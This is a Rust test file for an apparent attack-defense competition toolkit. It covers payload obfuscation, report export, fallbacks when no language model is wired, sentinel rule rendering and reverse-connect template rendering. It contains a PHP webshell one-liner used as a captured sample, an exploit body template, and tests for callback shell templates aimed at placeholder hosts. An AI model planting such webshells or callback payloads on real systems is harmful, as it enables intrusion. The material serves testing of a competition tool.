    assert!(dir1.is_dir());
    let readme = std::fs::read_to_string(dir1.join("README.md")).unwrap();
    assert!(readme.contains("勾陈赛后战报"), "README 统计头缺席");
    assert!(readme.contains("议题：2"), "README 议题计数与台账须同源");
    let timeline = std::fs::read_to_string(dir1.join("timeline.md")).unwrap();
    assert!(timeline.contains("recap_run"), "timeline 须含复盘事件行");
    assert!(
        dir1.join("audit").join("events.jsonl").is_file(),
        "audit/ 事件流水照搬缺席"
    );
    let manifest: serde_json::Value = serde_json::from_str(
        &std::fs::read_to_string(dir1.join("records").join("issues_manifest.json")).unwrap(),
    )
    .unwrap();
    assert_eq!(manifest["issues_total"], 2);
    assert_eq!(manifest["with_analysis"], 1);
    assert!(
        dir1.join("records")
            .join("issues")
            .join(format!("{}.json", analyzed.issue_id))
            .is_file(),
        "研判全档文件缺席"
    );
    assert!(
        dir1.join("records")
            .join("pipe_runs")
            .join("r-c1.json")
            .is_file(),
        "流水线实例照搬缺席"
    );
    assert!(
        dir1.join("records")
            .join("flags")
            .join("f-1.json")
            .is_file(),
        "得分物台账照搬缺席"
    );
    let csv = std::fs::read_to_string(dir1.join("usage.csv")).unwrap();
    assert!(
        csv.starts_with("date,input_tokens,output_tokens,llm_calls\n"),
        "usage.csv 表头缺席: {csv}"
    );
    assert!(
        csv.contains(&format!("{today},11,22,3")),
        "usage.csv 台账行缺席"
    );

    // 数据面零改动（只读复制——议题计数不变）。
    let issues_after = eng.with_issues(|s| s.all().len());
    assert_eq!(issues_after, 2);

    // 导出②：新目录不覆盖，首目录字节不变。
    let readme1 = std::fs::read(dir1.join("README.md")).unwrap();
    let v2 = eng.dossier_export().unwrap();
    let dir2 = std::path::PathBuf::from(v2["dir"].as_str().unwrap());
    assert_ne!(dir1, dir2, "重复导出须落新目录");
    assert_eq!(
        std::fs::read(dir1.join("README.md")).unwrap(),
        readme1,
        "首目录不得被改写"
    );

    // estop 不绑架：LLM 零参与——冻结中导出照常成功。
    let eng_frozen = engine_at(&env, None, Arc::new(AtomicBool::new(true)));
    eng_frozen.dossier_export().unwrap();
}

// ===========================================================================
// 批次五 D：流量混淆（入库即混淆）
// ===========================================================================

/// 三形态入库 round-trip + 内容寻址不变式（blob 与 sha256 都是混淆后
/// 字节）+ xor key 校验拒 + 词表越界拒 + b64/none 带 key 诚实忽略 +
/// 清单投影不回 key（manifest 本地留存）。
#[test]
fn payload_obf_roundtrip_and_key_gates() {
    let env = make_env(None);
    let p = paths_of(&env);
    p.ensure().unwrap();
    let engine = engine_at(&env, None, no_estop());
    use sha2::Digest as _;
    let sha_hex = |b: &[u8]| format!("{:x}", sha2::Sha256::digest(b));

    // xor：blob = 循环密钥异或字节；sha = 混淆后字节的 sha。
    let key = "0123456789abcdef"; // 16 字符下限
    let raw = b"PAYLOAD-XOR-BODY";
    let expect_xor: Vec<u8> = raw
        .iter()
        .enumerate()
        .map(|(i, b)| b ^ key.as_bytes()[i % key.len()])
        .collect();
    let v = engine
        .payload_add("pl-xor", &b64(raw), None, Some("xor"), Some(key))
        .unwrap();
    assert_eq!(v["obf"], "xor");
    let blob = std::fs::read(p.payload_blob_file(v["sha256"].as_str().unwrap())).unwrap();
    assert_eq!(
        blob, expect_xor,
        "blob 须为混淆后字节（serve 读什么发什么）"
    );
    assert_eq!(
        v["sha256"].as_str().unwrap(),
        sha_hex(&expect_xor),
        "sha256 须为混淆后字节的 sha（内容寻址不变式）"
    );

    // b64：blob = base64 字节形态。
    let raw2 = b"PAYLOAD-B64-BODY";
    let expect_b64 = {
        use base64::Engine as _;
        base64::engine::general_purpose::STANDARD
            .encode(raw2)
            .into_bytes()
    };
    let v2 = engine
        .payload_add("pl-b64", &b64(raw2), None, Some("b64"), None)
        .unwrap();
    assert_eq!(v2["obf"], "b64");
    let blob2 = std::fs::read(p.payload_blob_file(v2["sha256"].as_str().unwrap())).unwrap();
    assert_eq!(blob2, expect_b64);
    assert_eq!(v2["sha256"].as_str().unwrap(), sha_hex(&expect_b64));

    // none 缺省：blob = 原样（现状兼容零迁移）。
    let raw3 = b"PAYLOAD-RAW";
    let v3 = engine
        .payload_add("pl-none", &b64(raw3), None, None, None)
        .unwrap();
    assert_eq!(v3["obf"], "none");
    let blob3 = std::fs::read(p.payload_blob_file(v3["sha256"].as_str().unwrap())).unwrap();
    assert_eq!(blob3, raw3);

    // 清单投影不回 key；形态词表正确；manifest 盘上本地留存 key。
    let list = engine.payload_list().unwrap();
    let x = list["items"]
        .as_array()
        .unwrap()
        .iter()
        .find(|i| i["payload_id"] == "pl-xor")
        .unwrap();
    assert_eq!(x["obf"], "xor");
    assert!(x.get("obf_key").is_none(), "清单投影不得回 key");
    let manifest_raw = std::fs::read_to_string(p.payload_manifest_file()).unwrap();
    assert!(
        manifest_raw.contains(key),
        "manifest 须操作机本地留存 xor key"
    );

    // xor key 校验拒：缺席 / 过短 / 过长。
    let e1 = engine
        .payload_add("k1", &b64(b"x"), None, Some("xor"), None)
        .unwrap_err();
    assert!(e1.contains("obf_key"), "{e1}");
    let e2 = engine
        .payload_add("k2", &b64(b"x"), None, Some("xor"), Some("short-key-16"))
        .unwrap_err();
    assert!(e2.contains("16..=64"), "{e2}");
    let long: String = "k".repeat(65);
    let e3 = engine
        .payload_add("k3", &b64(b"x"), None, Some("xor"), Some(long.as_str()))
        .unwrap_err();
    assert!(e3.contains("16..=64"), "{e3}");

    // 词表越界拒。
    let e4 = engine
        .payload_add("k4", &b64(b"x"), None, Some("rot13"), None)
        .unwrap_err();
    assert!(e4.contains("词表越界"), "{e4}");

    // b64/none 带 key = 诚实忽略 + 注记（不猜不静默）。
    let v5 = engine
        .payload_add("k5", &b64(b"x"), None, Some("b64"), Some(key))
        .unwrap();
    assert!(
        v5["notes"]
            .as_array()
            .unwrap()
            .iter()
            .any(|n| n.as_str().unwrap().contains("诚实忽略")),
        "{v5}"
    );
}

/// script_run 消费端透明解码：xor 载荷落盘执行输出原文 marker。
#[cfg(unix)]
#[test]
fn payload_obf_script_run_decodes_xor() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let key = "knocker-side-prefixed-key"; // 25 字符
    let script = b"#!/bin/sh\necho OBF_DECODED_OK\n";
    engine
        .payload_add("obf-sh", &b64(script), None, Some("xor"), Some(key))
        .unwrap();
    let v = engine
        .script_run("obf-sh", "sh", None, Some("sh"), None)
        .unwrap();
    assert_eq!(v["code"], 0);
    assert!(
        v["output"].as_str().unwrap().contains("OBF_DECODED_OK"),
        "xor 载荷须透明解码执行: {:?}",
        v["output"]
    );
}

/// xor 清单缺 key（手编破损形态）= honest Err 不猜。
#[cfg(unix)]
#[test]
fn payload_obf_xor_missing_key_honest_err() {
    let env = make_env(None);
    let p = paths_of(&env);
    p.ensure().unwrap();
    let engine = engine_at(&env, None, no_estop());
    let key = "another-prefixed-key-32ch";
    engine
        .payload_add(
            "obf-sh",
            &b64(b"#!/bin/sh\necho X\n"),
            None,
            Some("xor"),
            Some(key),
        )
        .unwrap();
    // 手编清单剥 key（模拟破损；清单顶层是带 schema_version 的对象——
    // items 数组在 "items" 键下）。
    let mpath = p.payload_manifest_file();
    let mut m: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(&mpath).unwrap()).unwrap();
    m["items"].as_array_mut().expect("清单 items 须为数组")[0]["obf_key"] = serde_json::Value::Null;
    std::fs::write(&mpath, serde_json::to_string(&m).unwrap()).unwrap();
    let e = engine
        .script_run("obf-sh", "sh", None, Some("sh"), None)
        .unwrap_err();
    // BUG-20261216-008 装载口逐条校验上线后，坏条目（obf=xor 缺 key）在
    // 装载期即诚实拒——早于解码期，契约面从「无法解码」迁至
    // 「载荷清单条目非法…必须带 obf_key（需人工修复）」（007/008 漏随迁，
    // BUG-20261216-014 补）。
    assert!(e.contains("必须带 obf_key"), "{e}");
}

// ===========================================================================
// 批次五 E：无模型模式硬验收（§一裁决 7 / §2.4 接入点表）
// ===========================================================================

/// 全链路 e2e 一条贯穿（fake host 无 llm_complete 接线）：
/// 研判存疑挂起 → 缴获机械兜底 → 诊断机械标记 → 代班停步告警 →
/// 复盘机械直出 → 战报导出完整。终点自洽：存疑带仍挂起给人看，
/// 数据面零假绿（全链零 LLM 结论零计费）。
#[test]
fn no_model_full_chain_hard_acceptance() {
    let env = make_env(None);
    let p = paths_of(&env);
    p.ensure().unwrap();
    let engine = engine_at(&env, None, no_estop());

    // ① 研判存疑挂起：强信号机械直出，混淆存疑带保持待研判给人看。
    let scan_id = engine.start_scan(None).expect("预检应过");
    let record = wait_scan_done(&engine, &scan_id);
    let stats = stats_of(&record);
    assert_eq!(stats["direct_rule"], 1, "强信号规则直判零 LLM");
    assert_eq!(stats["judged"], 0);
    assert_eq!(
        stats["judge_pending"], 1,
        "存疑带挂起给人看（§2.4 研判无模型回落）"
    );
    let obf = issue_by_path(&engine, "shell2.php").expect("混淆议题应存在");
    assert_eq!(obf.status, issue_status::PENDING);
    assert!(
        record["notes"]
            .as_array()
            .unwrap()
            .iter()
            .any(|n| n.as_str().unwrap_or("").contains("未接线")),
        "研判诚实停注记: {:?}",
        record["notes"]
    );

    // ② 缴获机械兜底：gc_cmd 壳缴获 → 机械模板直出利用候选。
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    let shell_src = "<?php eval($_POST['gc_cmd']); ?>";
    let cap = engine
        .capture_add(
            Some(&t.target_id),
            "file",
            "shell.php",
            &b64(shell_src.as_bytes()),
            None,
            None,
        )
        .unwrap();
    let lev = engine
        .capture_leverage(cap["capture_id"].as_str().unwrap(), None)
        .unwrap();
    assert_eq!(
        lev["source"], "mechanical",
        "无模型 = 机械兜底（§2.4 缴获利用生成回落）"
    );
    assert_eq!(lev["candidate"]["body_template"], "gc_cmd=<命令>");
    let lev_notes = lev["notes"]
        .as_array()
        .unwrap()
        .iter()
        .map(|n| n.as_str().unwrap_or_default())
        .collect::<Vec<_>>()
        .join("\n");
    assert!(
        lev_notes.contains("未接线") && lev_notes.contains("机械兜底直出"),
        "{lev_notes}"
    );

    // ③④ 共用执行端点：诊断失败实例 1 发 + 代班失败实例 1 发 = 恰 2
    //（accepts 精确值——端点收满才退出，多给尾部 join 永久阻塞）。
    let (u, srv) = spawn_exec_endpoint(2, "OUT TFAIL END".to_string());
    let eid = add_exec_entry(&engine, &t.target_id, &u);

    // ③ 诊断机械标记：契约 expect 不满足 → 机械对照定位首坏步 + 告警给人。
    write_pipe(
        &env,
        &serde_json::json!({
            "schema_version": 1, "pipe_id": "p-diag", "title": "诊断",
            "risk": "high", "note": "",
            "steps": [{
                "step_id": "e", "title": "e", "kind": "exec", "args": {"cmd": "id"},
                "expect": {"output_contains": ["MAGIC"]}, "on_fail": "abort"
            }]
        }),
    );
    let v = engine
        .pipe_run(
            "p-diag",
            std::slice::from_ref(&t.target_id),
            std::slice::from_ref(&eid),
            None,
            None,
            None,
            &BTreeMap::new(),
            false,
        )
        .unwrap();
    let diag_rid = v["runs"][0]["run_id"].as_str().unwrap().to_string();
    wait_terminal(&engine, &diag_rid);
    let d = engine.diag_run(&diag_rid).unwrap();
    assert_eq!(
        d["first_bad_step"], "e",
        "机械对照标记首坏步（§2.4 诊断巡检回落）"
    );
    assert_eq!(d["ai_available"], false);
    let symptoms = d["symptoms"]
        .as_array()
        .unwrap()
        .iter()
        .map(|x| x.as_str().unwrap_or_default())
        .collect::<Vec<_>>()
        .join("\n");
    assert!(symptoms.contains("expect 未命中子串"), "{symptoms}");
    let d_notes = d["notes"]
        .as_array()
        .unwrap()
        .iter()
        .map(|x| x.as_str().unwrap_or_default())
        .collect::<Vec<_>>()
        .join("\n");
    assert!(
        d_notes.contains("未接线") && d_notes.contains("机械结论直出"),
        "{d_notes}"
    );

    // ④ 代班停步告警：降级链穷尽触达 ai:takeover，无模型 = 停步告警
    //（审批闸放行后败给无模型——诚实降级，永不静默接管）。
    let mut tk = serde_json::json!({
        "schema_version": 1, "pipe_id": "p-tk", "title": "代班",
        "risk": "high", "note": "",
        "steps": [{
            "step_id": "e", "title": "e", "kind": "exec", "args": {"cmd": "broken-cmd"},
            "expect": {"output_contains": ["TAKEOVER-MARK"]},
            "degrade": ["ai:takeover"]
        }]
    });
    tk["takeover_ack"] = serde_json::json!(true);
    write_pipe(&env, &tk);
    let v = engine
        .pipe_run(
            "p-tk",
            std::slice::from_ref(&t.target_id),
            std::slice::from_ref(&eid),
            None,
            None,
            None,
            &BTreeMap::new(),
            true, // 操作员当场批——闸放行，败给无模型
        )
        .unwrap();
    let tk_rid = v["runs"][0]["run_id"].as_str().unwrap().to_string();
    let tk_run = wait_terminal(&engine, &tk_rid);
    assert_eq!(tk_run["status"], "failed");
    assert_eq!(
        tk_run["steps"][0]["taken_over"], false,
        "停步告警 = 永不静默接管"
    );
    assert_eq!(tk_run["steps"][0]["attempts"], 1, "LLM 不可用不计入尝试");
    let tk_notes = notes_join(&tk_run);
    assert!(
        tk_notes.contains("AI 代班失败") && tk_notes.contains("停步告警"),
        "{tk_notes}"
    );

    // ⑤ 复盘机械直出：统计在场、叙事缺席、回落注记。
    let r = engine.recap_run().unwrap();
    assert!(r.get("narrative").is_none(), "无模型不得有叙事");
    let r_notes = r["notes"]
        .as_array()
        .unwrap()
        .iter()
        .map(|n| n.as_str().unwrap_or_default())
        .collect::<Vec<_>>()
        .join("\n");
    assert!(
        r_notes.contains("未接线") && r_notes.contains("机械统计直出"),
        "{r_notes}"
    );
    let rs = &r["stats"];
    assert_eq!(rs["issues"]["total"], 2, "复盘统计与台账同源");
    assert_eq!(rs["captures"]["total"], 1);
    assert_eq!(rs["pipes"]["terminal"], 2, "诊断+代班两实例终态");
    assert_eq!(rs["pipes"]["ok"], 0, "全败——无模型全链不假绿");

    // ⑥ 战报导出完整：复盘事件进 timeline，全链数据面进 records。
    let v = engine.dossier_export().unwrap();
    assert_eq!(v["exported"], true);
    let dir = std::path::PathBuf::from(v["dir"].as_str().unwrap());
    let readme = std::fs::read_to_string(dir.join("README.md")).unwrap();
    assert!(readme.contains("勾陈赛后战报"));
    assert!(readme.contains("议题：2"), "README 计数与台账同源");
    let timeline = std::fs::read_to_string(dir.join("timeline.md")).unwrap();
    assert!(timeline.contains("recap_run"), "复盘事件进时间线");
    assert!(dir.join("audit").join("events.jsonl").is_file());
    let manifest: serde_json::Value = serde_json::from_str(
        &std::fs::read_to_string(dir.join("records").join("issues_manifest.json")).unwrap(),
    )
    .unwrap();
    assert_eq!(manifest["issues_total"], 2);
    assert_eq!(
        manifest["with_analysis"], 1,
        "强信号直出有结论、存疑挂起无结论——无模型不落假结论"
    );
    assert!(
        dir.join("records")
            .join("captures")
            .join(format!("{}.json", cap["capture_id"].as_str().unwrap()))
            .is_file(),
        "缴获台账进 records"
    );
    assert!(
        dir.join("records")
            .join("diagnostics")
            .read_dir()
            .map(|rd| rd.count())
            .unwrap_or(0)
            > 0,
        "诊断档进 records"
    );
    assert!(
        dir.join("records")
            .join("pipe_runs")
            .join(format!("{}.json", tk_rid))
            .is_file(),
        "代班停步实例进 records"
    );
    assert!(dir.join("usage.csv").is_file());

    // 终点自洽：数据面零改动 + 存疑带仍挂起给人看。
    assert_eq!(engine.with_issues(|s| s.all().len()), 2);
    assert_eq!(
        issue_by_path(&engine, "shell2.php").unwrap().status,
        issue_status::PENDING,
        "全链跑完存疑带仍挂起——无模型模式硬验收核心"
    );
    let _ = srv.join().unwrap();
}

/// §2.4 接入点表无模型回落清单（七点逐点钉——一测钉全表；每点断言
/// 各自回落形态与注记词汇，与分臂深度测试互为表里）。
#[test]
fn no_model_fallback_inventory_seven_access_points() {
    let env = make_env(None);
    write_recon_seed_files(&env);
    let p = paths_of(&env);
    p.ensure().unwrap();
    let engine = engine_at(&env, None, no_estop());

    // ① 研判：存疑挂起给人看（judge_pending 保 pending + 诚实停注记）。
    let scan_id = engine.start_scan(None).unwrap();
    let record = wait_scan_done(&engine, &scan_id);
    assert_eq!(stats_of(&record)["judge_pending"], 1);
    assert!(
        record["notes"]
            .as_array()
            .unwrap()
            .iter()
            .any(|n| n.as_str().unwrap_or("").contains("候选保持待研判")),
        "①研判回落注记: {:?}",
        record["notes"]
    );

    // ② 指纹结构：机械指纹表直出（快照 fingerprint 表恒机械——零 LLM）。
    let recon = engine.recon_run().unwrap();
    let fps = recon["fingerprint"].as_array().unwrap();
    assert!(
        fps.iter().any(|f| f["name"] == "PHP"),
        "②指纹结构机械直出: {fps:?}"
    );
    let sens = recon["sensitive"].as_array().unwrap();
    assert!(
        !sens.is_empty(),
        "②敏感面机械存疑标记在场（§2.4 指纹结构回落）"
    );

    // ③ 攻击思路：情报库机械匹配直出候选（指纹→CVE→POC，零 LLM）。
    let entry = serde_json::json!({
        "intel_id": "i-thinkphp",
        "title": "ThinkPHP RCE 集合",
        "cve": "CVE-2022-46169",
        "fingerprints": ["thinkphp", "tp5-rce"],
        "poc_ref": "pocs/thinkphp",
        "note": "5.x multi-RCE"
    });
    engine.intel_add(mk_intel(&entry)).unwrap();
    let m = engine
        .intel_match(&["php-thinkphp-rce".to_string()])
        .unwrap();
    assert_eq!(m["count"], 1, "③攻击思路机械匹配直出");
    assert_eq!(m["items"][0]["matched"][0], "thinkphp");

    // ④ 缴获利用生成：机械模板直出（source=mechanical + 未接线注记）。
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    let shell_src = "<?php eval($_POST['gc_cmd']); ?>";
    let cap = engine
        .capture_add(
            Some(&t.target_id),
            "file",
            "shell.php",
            &b64(shell_src.as_bytes()),
            None,
            None,
        )
        .unwrap();
    let lev = engine
        .capture_leverage(cap["capture_id"].as_str().unwrap(), None)
        .unwrap();
    assert_eq!(lev["source"], "mechanical", "④缴获利用机械模板直出");

    // ⑤⑥ 共用执行端点（各 1 发 = 恰 2）。
    let (u, srv) = spawn_exec_endpoint(2, "OUT TFAIL END".to_string());
    let eid = add_exec_entry(&engine, &t.target_id, &u);

    // ⑤ 诊断巡检：机械对照标记首坏步 + 告警给人（机械结论直出注记）。
    write_pipe(
        &env,
        &serde_json::json!({
            "schema_version": 1, "pipe_id": "p-diag", "title": "诊断",
            "risk": "high", "note": "",
            "steps": [{
                "step_id": "e", "title": "e", "kind": "exec", "args": {"cmd": "id"},
                "expect": {"output_contains": ["MAGIC"]}, "on_fail": "abort"
            }]
        }),
    );
    let v = engine
        .pipe_run(
            "p-diag",
            std::slice::from_ref(&t.target_id),
            std::slice::from_ref(&eid),
            None,
            None,
            None,
            &BTreeMap::new(),
            false,
        )
        .unwrap();
    let diag_rid = v["runs"][0]["run_id"].as_str().unwrap().to_string();
    wait_terminal(&engine, &diag_rid);
    let d = engine.diag_run(&diag_rid).unwrap();
    assert_eq!(d["first_bad_step"], "e", "⑤诊断机械标记首坏步");
    let d_notes = d["notes"]
        .as_array()
        .unwrap()
        .iter()
        .map(|x| x.as_str().unwrap_or_default())
        .collect::<Vec<_>>()
        .join("\n");
    assert!(
        d_notes.contains("未接线") && d_notes.contains("机械结论直出"),
        "⑤诊断巡检回落注记: {d_notes}"
    );

    // ⑥ AI 代班：停步告警（降级链穷尽 + 开关批过仍败给无模型——永不接管）。
    let mut tk = serde_json::json!({
        "schema_version": 1, "pipe_id": "p-tk", "title": "代班",
        "risk": "high", "note": "",
        "steps": [{
            "step_id": "e", "title": "e", "kind": "exec", "args": {"cmd": "broken-cmd"},
            "expect": {"output_contains": ["TAKEOVER-MARK"]},
            "degrade": ["ai:takeover"]
        }]
    });
    tk["takeover_ack"] = serde_json::json!(true);
    write_pipe(&env, &tk);
    let v = engine
        .pipe_run(
            "p-tk",
            std::slice::from_ref(&t.target_id),
            std::slice::from_ref(&eid),
            None,
            None,
            None,
            &BTreeMap::new(),
            true,
        )
        .unwrap();
    let tk_rid = v["runs"][0]["run_id"].as_str().unwrap().to_string();
    let tk_run = wait_terminal(&engine, &tk_rid);
    assert_eq!(tk_run["steps"][0]["taken_over"], false, "⑥永不静默接管");
    let tk_notes = notes_join(&tk_run);
    assert!(
        tk_notes.contains("AI 代班失败") && tk_notes.contains("停步告警"),
        "⑥AI 代班回落: {tk_notes}"
    );

    // ⑦ 复盘：机械统计直出（叙事缺席 + 未接线注记 + 七点全量统计在场）。
    let r = engine.recap_run().unwrap();
    assert!(r.get("narrative").is_none(), "⑦无模型不得有叙事");
    let r_notes = r["notes"]
        .as_array()
        .unwrap()
        .iter()
        .map(|n| n.as_str().unwrap_or_default())
        .collect::<Vec<_>>()
        .join("\n");
    assert!(
        r_notes.contains("未接线") && r_notes.contains("机械统计直出"),
        "⑦复盘回落注记: {r_notes}"
    );
    let rs = &r["stats"];
    assert_eq!(rs["issues"]["total"], 2);
    assert_eq!(rs["captures"]["total"], 1);
    assert_eq!(rs["pipes"]["terminal"], 2);
    let _ = srv.join().unwrap();
}

/// 种子渲染完整性门禁：seeds/language/*/gd.tmpl 必须全量通过 render_gd_template。
/// 背景（2026-12-07 实弹演练发现）：哨兵注释文档自指后门占位符字节序列，触发
/// 渲染器毒检误拒——种子从未过渲染器测试，缺口放行了这批坏种子。本门禁堵住
/// 「种子与渲染契约脱节」类回归：模板占位缺失、毒检字节、字节帽超标在 CI 即红。
#[test]
fn seed_gd_templates_render_clean() {
    let mut langs: Vec<String> =
        std::fs::read_dir(Path::new(env!("CARGO_MANIFEST_DIR")).join("seeds/language"))
            .expect("读 seeds/language 目录")
            .filter_map(|e| e.ok())
            .map(|e| e.path())
            .filter(|p| p.is_dir() && p.join("gd.tmpl").is_file())
            .map(|p| p.file_name().unwrap().to_string_lossy().to_string())
            .collect();
    langs.sort(); // read_dir 顺序是平台细节，断言与报告需确定性
    assert!(langs.len() >= 6, "种子哨兵语言目录数异常: {langs:?}");
    for lang in &langs {
        let path = Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("seeds/language")
            .join(lang)
            .join("gd.tmpl");
        let tmpl = std::fs::read_to_string(&path)
            .unwrap_or_else(|e| panic!("读种子模板 {}: {e}", path.display()));
        let out = super::defense::render_gd_template(
            &tmpl,
            lang,
            "record",
            &[r"strong:content_regex:eval\s*\(".to_string()],
            "sentinel.events.jsonl",
        )
        .unwrap_or_else(|e| panic!("种子 {lang}/gd.tmpl 渲染失败: {e}"));
        assert!(
            out.contains("sentinel.events.jsonl"),
            "{lang} 渲染产物缺事件档路径嵌入"
        );
        assert!(
            !out.contains("__GCRULES_EMBED__") && !out.contains("__GCEVENTS_EMBED__"),
            "{lang} 渲染产物残留占位符"
        );
    }
}

/// BUG-20261216-010 回归锁（校验门）：占位符 token 是嵌入协议保留字——
/// 规则 needle 含 `__GCEVENTS_EMBED__` 时，render_gd_template 的第二遍
/// replace 会把它静默吞换成事件档路径（校验过的 needle ≠ 部署的 needle，
/// 拦截黑名单静默变形）。校验门与渲染兜底双侧同源闸（GD_MARK_*）。
#[test]
fn hook_rule_marker_token_rejected() {
    let err = super::defense::validate_hook_rule("path:admin__GCEVENTS_EMBED__x")
        .expect_err("占位符 token 必须被校验门拒绝");
    assert!(err.contains("占位符"), "got: {err}");
    let err = super::defense::validate_hook_rule("param:a__GCRULES_EMBED__b")
        .expect_err("rules 占位符同为保留字");
    assert!(err.contains("占位符"), "got: {err}");
    // 合法 needle 不受影响（闸只打保留字 token）。
    super::defense::validate_hook_rule("path:/admin/upload").unwrap();
}

/// BUG-20261216-010 回归锁（渲染兜底）：嵌入串自身含占位符 token 时渲染
/// 必须 loud 拒——否则第二遍 replace 静默吞换，部署产物与校验输入背离。
/// 兜底覆盖校验门旁路（存量台账重渲染 asset_sweep / 种子直渲等）。
#[test]
fn gd_render_embed_marker_hazard_loud_reject() {
    let tmpl = "<?php // GCSDS sentinel\n$__rules_txt = '__GCRULES_EMBED__';\n$__evf = '__GCEVENTS_EMBED__';\n// GCSDE\n";
    let err = super::defense::render_gd_template(
        tmpl,
        "php",
        "record",
        &["path:admin__GCEVENTS_EMBED__x".to_string()],
        "C:/mon/sentinel.events.jsonl",
    )
    .expect_err("嵌入串含占位符 token 必须渲染兜底拒绝（而非静默吞换）");
    assert!(err.contains("占位符"), "got: {err}");
    // 干净规则照常渲染（兜底不误伤）。
    let out = super::defense::render_gd_template(
        tmpl,
        "php",
        "record",
        &["path:/admin".to_string()],
        "C:/mon/sentinel.events.jsonl",
    )
    .unwrap();
    assert!(out.contains("path:/admin"));
    assert!(!out.contains("__GCEVENTS_EMBED__"));
}

// ---------------------------------------------------------------------------
// CS 回连引擎臂（种子门禁 + 纯函数契约——引擎态/会话 e2e 归 tool_tests）
// ---------------------------------------------------------------------------

/// 种子渲染完整性门禁：seeds/language/*/cs.tmpl 必须全量过 cs_render_template，
/// 且种子目录与投放形态表（CS_LANG_LAUNCH）**双向对齐**——单侧新增即红
/// （表在册种子缺席 = cs_launch 模板缺席；种子在册表不认 = cs_launch 诚实
/// 拒——两者都是「种子与投放契约脱节」类回归，CI 即红不进实弹）。
#[test]
fn seed_cs_templates_render_clean() {
    let root = Path::new(env!("CARGO_MANIFEST_DIR")).join("seeds/language");
    let mut langs: Vec<String> = std::fs::read_dir(&root)
        .expect("读 seeds/language 目录")
        .filter_map(|e| e.ok())
        .map(|e| e.path())
        .filter(|p| p.is_dir() && p.join("cs.tmpl").is_file())
        .map(|p| p.file_name().unwrap().to_string_lossy().to_string())
        .collect();
    langs.sort(); // read_dir 顺序是平台细节，断言与报告需确定性
    assert!(langs.len() >= 8, "种子回连语言目录数异常: {langs:?}");
    let table: Vec<&str> = crate::model::CS_LANG_LAUNCH.iter().map(|e| e.0).collect();
    for lang in &langs {
        assert!(
            table.contains(&lang.as_str()),
            "种子 {lang}/cs.tmpl 不在投放形态表（CS_LANG_LAUNCH）——cs_launch 会诚实拒；补表或删种子"
        );
    }
    for t in &table {
        assert!(
            langs.iter().any(|l| l == t),
            "投放形态表在册 {t} 缺种子 cs.tmpl——cs_render/cs_launch 会模板缺席；补种子或删表"
        );
    }
    for lang in &langs {
        let path = root.join(lang).join("cs.tmpl");
        let tmpl = std::fs::read_to_string(&path)
            .unwrap_or_else(|e| panic!("读种子模板 {}: {e}", path.display()));
        let out = super::cshell::cs_render_template(&tmpl, "10.0.0.1", 4444, "tok12345678")
            .unwrap_or_else(|e| panic!("种子 {lang}/cs.tmpl 渲染失败: {e}"));
        for ph in crate::model::CS_PLACEHOLDERS {
            assert!(
                !out.contains(&format!("{{{ph}}}")),
                "{lang} 渲染产物残留占位符 {{{ph}}}"
            );
        }
        assert!(out.contains("10.0.0.1"), "{lang} 渲染产物缺回连地址嵌入");
        assert!(out.contains("4444"), "{lang} 渲染产物缺回连口嵌入");
        assert!(out.contains("tok12345678"), "{lang} 渲染产物缺 token 嵌入");
        assert!(
            out.len() <= 4 * 1024,
            "{lang} 渲染产物 {} 字节超帽（≤4096——exec-drop base64 后须进执行通道命令帽）",
            out.len()
        );
        // GC1 协议纪律三钉（执行件侧逐包核对——魔数/帧魔数/输出自帽缺一
        // 就是「能回连不能干活」的半截执行件）。
        assert!(out.contains("GC1 "), "{lang} 缺问候行魔数 GC1");
        assert!(out.contains("GC2 "), "{lang} 缺结果帧魔数 GC2");
        assert!(out.contains("65536"), "{lang} 缺输出自帽 65536");
    }
}

/// asp 包复合形态门禁：标记行（`<!--GC_PS_BEGIN-->`）之后的尾部必须与
/// powershell/cs.tmpl **逐字节同源**（README 承诺——触发面摘尾写的临时
/// .ps1 就是这批字节；两件漂移 = asp 投放出来的执行件没经过渲染门禁）。
#[test]
fn seed_asp_cs_stager_tail_is_powershell_verbatim() {
    let root = Path::new(env!("CARGO_MANIFEST_DIR")).join("seeds/language");
    let asp = std::fs::read_to_string(root.join("asp").join("cs.tmpl")).expect("读 asp/cs.tmpl");
    let ps = std::fs::read_to_string(root.join("powershell").join("cs.tmpl"))
        .expect("读 powershell/cs.tmpl");
    const MARKER: &str = "<!--GC_PS_BEGIN-->";
    let at = asp
        .find(MARKER)
        .unwrap_or_else(|| panic!("asp/cs.tmpl 缺标记行 {MARKER}——触发面摘尾失效"));
    let tail = asp[at + MARKER.len()..].trim_start_matches(['\r', '\n']);
    assert_eq!(
        tail, ps,
        "asp/cs.tmpl 标记尾与 powershell/cs.tmpl 漂移——触发面写出的 .ps1 不再是门禁过的那批字节"
    );
    // 标记行全文只出现一次：触发面代码用拼接字面量避开自匹配——若有人
    // 把代码里的字面量改成连续形态，InStr 会先命中自己的代码（摘尾错位）。
    assert_eq!(
        asp.matches(MARKER).count(),
        1,
        "标记行 {MARKER} 在 asp/cs.tmpl 出现多次——InStr 摘尾会命中错位"
    );
}

/// cs_render_template 契约（cs_render/cs_launch 共用真相源）：三占位符
/// 全渲染 / 未知占位符 loud 拒 / 缺占位符 loud 拒 / 渲染后为空拒 / 超帽拒。
#[test]
fn cs_render_template_contract() {
    let ok = super::cshell::cs_render_template(
        "connect('{callback_host}', {callback_port}); auth('{token}')",
        "10.1.2.3",
        8443,
        "tok-12345678",
    )
    .unwrap();
    assert_eq!(
        ok, "connect('10.1.2.3', 8443); auth('tok-12345678')",
        "三占位符全渲染"
    );
    // 未知占位符（模板手编 typo 在投放前被看见）。
    let e = super::cshell::cs_render_template(
        "x {callback_host} {evil} {token}",
        "h",
        1,
        "tok-12345678",
    )
    .unwrap_err();
    assert!(e.contains("未知占位符") && e.contains("evil"), "got: {e}");
    // 缺一枚（callback_port 缺席）。
    let e = super::cshell::cs_render_template("x {callback_host} {token}", "h", 1, "tok-12345678")
        .unwrap_err();
    assert!(
        e.contains("缺占位符") && e.contains("callback_port"),
        "got: {e}"
    );
    // 渲染后为空（全占位符模板 + 空值域不可能——host/port/token 都非空；
    // 空模板直接空）。
    let e = super::cshell::cs_render_template("", "h", 1, "tok-12345678").unwrap_err();
    assert!(e.contains("缺占位符"), "空模板先撞缺占位符: {e}");
